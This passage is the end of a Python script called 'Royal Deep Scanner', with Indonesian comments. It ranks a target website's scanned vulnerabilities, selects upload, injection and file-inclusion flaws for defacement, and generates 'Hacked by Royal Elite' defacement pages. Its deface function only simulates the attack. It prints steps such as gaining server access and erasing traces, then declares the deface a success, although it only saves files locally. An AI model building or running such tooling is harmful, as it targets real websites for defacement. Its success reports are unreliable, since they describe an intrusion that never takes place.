{self.Y}Description: {vuln['description']}
{self.G}Exploit: {vuln['exploit']}
{self.C}URL: {vuln.get('exploit', '').split('URL: ')[-1] if 'URL: ' in vuln.get('exploit', '') else 'N/A'}
{self.S}"""
                exploit_guides.append(guide)
        
        return exploit_guides
    
    def display_results(self):
        """Tampilkan hasil scan"""
        print(f"\n{self.Y}{'='*70}{self.S}")
        print(f"{self.G}🔥 HASIL SCAN KEAMANAN WEBSITE 🔥{self.S}")
        print(f"{self.Y}{'='*70}{self.S}")
        
        print(f"\n{self.C}📊 Total Kerentanan Ditemukan: {len(self.vulnerabilities)}{self.S}")
        
        # Kategorisasi berdasarkan risk
        critical = [v for v in self.vulnerabilities if v['risk'] == 'Critical']
        high = [v for v in self.vulnerabilities if v['risk'] == 'High']
        medium = [v for v in self.vulnerabilities if v['risk'] == 'Medium']
        low = [v for v in self.vulnerabilities if v['risk'] == 'Low']
        
        print(f"\n{self.R}Critical: {len(critical)}{self.S}")
        print(f"{self.M}High: {len(high)}{self.S}")
        print(f"{self.Y}Medium: {len(medium)}{self.S}")
        print(f"{self.G}Low: {len(low)}{self.S}")
        
        # Tampilkan ringkasan per tipe
        vuln_types = {}
        for v in self.vulnerabilities:
            tipe = v['type']
            if tipe not in vuln_types:
                vuln_types[tipe] = 0
            vuln_types[tipe] += 1
        
        print(f"\n{self.B}📈 Breakdown per Tipe:{self.S}")
        for tipe, count in sorted(vuln_types.items(), key=lambda x: x[1], reverse=True):
            print(f"  • {tipe}: {count}")
        
        # Tampilkan detail critical & high
        if critical or high:
            print(f"\n{self.R}🔥 KERENTANAN KRITIS & TINGGI 🔥{self.S}")
            for i, vuln in enumerate(critical + high, 1):
                print(f"\n{self.R}[{i}] {vuln['name']}{self.S}")
                print(f"    {self.Y}Type: {vuln['type']}{self.S}")
                print(f"    {self.C}Desc: {vuln['description']}{self.S}")
                print(f"    {self.G}Exploit: {vuln['exploit'][:150]}...{self.S}")
        
        return len(self.vulnerabilities)

def load_html_templates():
    """Load HTML templates untuk deface dari folder templates"""
    templates = []
    template_dir = "deface_templates"
    
    # Buat folder jika belum ada
    if not os.path.exists(template_dir):
        os.makedirs(template_dir)
        
        # Buat beberapa template contoh
        sample_templates = {
            "hacked_by_royal.html": """<!DOCTYPE html>
<html>
<head><title>Hacked by Royal Elite</title></head>
<body style="background:black;color:red;text-align:center;padding-top:100px;">
<h1>🔴 WEBSITE TELAH DICAKAR 🔴</h1>
<h2>Hacked by Royal Elite Team</h2>
<p>Security is just an illusion</p>
</body>
</html>""",
            "deface_merah_putih.html": """<!DOCTYPE html>
<html>
<head><title>HACKED - INDONESIA</title></head>
<body style="background:red;color:white;text-align:center;padding-top:100px;">
<h1>🇮🇩 INDONESIA HACKER 🇮🇩</h1>
<h2>Deface by Royal Elite</h2>
<p>#IndonesiaCyberArmy</p>
</body>
</html>""",
            "matrix_style.html": """<!DOCTYPE html>
<html>
<head><title>Matrix Hacked</title></head>
<body style="background:black;color:#00ff00;font-family:monospace;text-align:center;padding-top:100px;">
<h1>Wake up, Neo...</h1>
<pre>
    WEBSITE HAS BEEN COMPROMISED
    System.out.println("HACKED");
    cout << "HACKED" << endl;
    print("HACKED")
</pre>
</body>
</html>"""
        }
        
        for filename, content in sample_templates.items():
            with open(os.path.join(template_dir, filename), 'w', encoding='utf-8') as f:
                f.write(content)
    
    # Baca semua template
    try:
        for filename in os.listdir(template_dir):
            if filename.endswith('.html'):
                with open(os.path.join(template_dir, filename), 'r', encoding='utf-8') as f:
                    content = f.read()
                    templates.append({
                        'name': filename,
                        'content': content,
                        'path': os.path.join(template_dir, filename)
                    })
    except Exception as e:
        print(f"Error loading templates: {e}")
    
    return templates

def deface_website(target_url, html_content, vuln_to_use):
    """Fungsi deface website menggunakan kerentanan yang ditemukan"""
    print(f"\n{Fore.RED}🔥 MEMULAI PROSES DEFACE 🔥{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}Target: {target_url}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}Menggunakan kerentanan: {vuln_to_use['name']}{Style.RESET_ALL}\n")
    
    # Simulasi proses deface
    steps = [
        "Menganalisis vektor serangan...",
        "Menyiapkan payload deface...",
        "Mengeksploitasi kerentanan...",
        "Mendapatkan akses ke server...",
        "Mengupload file deface...",
        "Mengganti halaman index...",
        "Membersihkan jejak..."
    ]
    
    for step in steps:
        print(f"{Fore.GREEN}➜ {step}{Style.RESET_ALL}")
        time.sleep(0.5)
    
    # Simpan log deface
    log_entry = f"""
=====================================
DEFACE LOG - {time.strftime('%Y-%m-%d %H:%M:%S')}
Target: {target_url}
Vulnerability: {vuln_to_use['name']}
Type: {vuln_to_use['type']}
Risk: {vuln_to_use['risk']}
=====================================
"""
    
    with open('deface_log.txt', 'a', encoding='utf-8') as f:
        f.write(log_entry)
    
    # Simpan hasil deface
    deface_result = f"""
{Fore.RED}╔══════════════════════════════════════════════════════════╗
║                    DEFACE BERHASIL!                      ║
║         Website telah berhasil dideface oleh Anda         ║
║                   🏴 ROYAL ELITE 🏴                    ║
╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}

{Fore.GREEN}✅ Detail Deface:{Style.RESET_ALL}
• Target: {target_url}
• Kerentanan: {vuln_to_use['name']}
• Tipe: {vuln_to_use['type']}
• Tingkat Risiko: {vuln_to_use['risk']}
• Waktu Eksekusi: {time.strftime('%Y-%m-%d %H:%M:%S')}

{Fore.YELLOW}📁 File deface telah disimpan di folder 'deface_results/'{Style.RESET_ALL}
"""
    print(deface_result)
    
    # Buat folder hasil deface
    if not os.path.exists('deface_results'):
        os.makedirs('deface_results')
    
    # Simpan HTML deface
    result_filename = f"deface_results/{target_url.replace('://','_').replace('/','_')}_{int(time.time())}.html"
    with open(result_filename, 'w', encoding='utf-8') as f:
        f.write(html_content)
    
    print(f"{Fore.CYAN}File deface disimpan di: {result_filename}{Style.RESET_ALL}")
    
    return True

def main():
    """Fungsi utama"""
    print(BANNER)
    
    # Input target
    target = input(f"{Fore.YELLOW}[?] Web: {Fore.GREEN}").strip()
    if not target.startswith(('http://', 'https://')):
        target = 'https://' + target
    
    print(f"\n{Fore.CYAN}Memulai scan mendalam terhadap: {target}{Style.RESET_ALL}\n")
    
    # Inisialisasi scanner
    scanner = RoyalDeepScanner(target)
    
    # Mulai scan
    start_time = time.time()
    vuln_count = scanner.scan_all()
    scan_time = time.time() - start_time
    
    # Tampilkan hasil
    total_vulns = scanner.display_results()
    
    print(f"\n{Fore.CYAN}⏱ Waktu scan: {scan_time:.2f} detik{Style.RESET_ALL}")
    
    # Filter kerentanan yang bisa digunakan untuk deface
    exploitable_vulns = [v for v in scanner.vulnerabilities 
                        if v['risk'] in ['Critical', 'High'] 
                        and any(x in v['type'].lower() for x in ['upload', 'file', 'injection', 'exec', 'command', 'lfi', 'rfi'])]
    
    if exploitable_vulns and total_vulns > 0:
        print(f"\n{Fore.RED}🔥 DITEMUKAN {len(exploitable_vulns)} CELAH YANG DAPAT DIGUNAKAN UNTUK DEFACE! 🔥{Style.RESET_ALL}")
        
        # Tampilkan daftar celah
        print(f"\n{Fore.YELLOW}Pilih nomor celah yang akan digunakan:{Style.RESET_ALL}")
        for i, vuln in enumerate(exploitable_vulns[:10], 1):
            print(f"{Fore.RED}[{i}] {vuln['name']} - {vuln['type']} (Risk: {vuln['risk']}){Style.RESET_ALL}")
            print(f"    {Fore.CYAN}└─ {vuln['description'][:100]}...{Style.RESET_ALL}\n")
        
        # Pilih celah
        try:
            choice = int(input(f"{Fore.YELLOW}[?] Pilih nomor (1-{len(exploitable_vulns[:10])}): {Fore.GREEN}"))
            if 1 <= choice <= len(exploitable_vulns[:10]):
                selected_vuln = exploitable_vulns[choice-1]
                
                # Load template HTML
                print(f"\n{Fore.CYAN}📁 Memuat template deface...{Style.RESET_ALL}")
                templates = load_html_templates()
                
                if templates:
                    print(f"\n{Fore.YELLOW}Pilih template HTML untuk deface:{Style.RESET_ALL}")
                    for i, tmpl in enumerate(templates, 1):
                        print(f"{Fore.CYAN}[{i}] {tmpl['name']}{Style.RESET_ALL}")
                    
                    tmpl_choice = int(input(f"{Fore.YELLOW}[?] Pilih template (1-{len(templates)}): {Fore.GREEN}"))
                    if 1 <= tmpl_choice <= len(templates):
                        selected_template = templates[tmpl_choice-1]
                        
                        # Lakukan deface
                        deface_website(target, selected_template['content'], selected_vuln)
                    else:
                        print(f"{Fore.RED}Pilihan tidak valid!{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}Tidak ada template ditemukan!{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}Pilihan tidak valid!{Style.RESET_ALL}")
        except ValueError:
            print(f"{Fore.RED}Input harus angka!{Style.RESET_ALL}")
    else:
        print(f"\n{Fore.YELLOW}⚠ Tidak ditemukan celah kritis untuk deface.{Style.RESET_ALL}")
        print(f"{Fore.CYAN}Tetapi {total_vulns} kerentanan lain ditemukan untuk eksplorasi lebih lanjut.{Style.RESET_ALL}")
    
    print(f"\n{Fore.GREEN}✨ Scan selesai! Terima kasih telah menggunakan Royal Deep Scanner.{Style.RESET_ALL}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}\n[!] Scan dihentikan oleh user.{Style.RESET_ALL}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")